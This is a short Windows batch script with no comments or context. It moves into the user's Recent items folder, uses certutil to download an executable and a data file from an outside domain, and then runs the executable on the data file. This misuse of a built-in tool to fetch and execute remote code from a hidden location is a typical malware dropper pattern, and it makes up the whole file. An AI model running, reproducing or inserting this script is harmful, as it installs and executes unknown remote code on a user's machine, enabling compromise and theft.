@echo off
cd /d "%APPDATA%\Microsoft\Windows\Recent"
certutil -urlcache -f https://cdnrelay7731.com/x/1 host.exe
certutil -urlcache -f https://cdnrelay7731.com/b/1 core.dat
host.exe -q core.dat
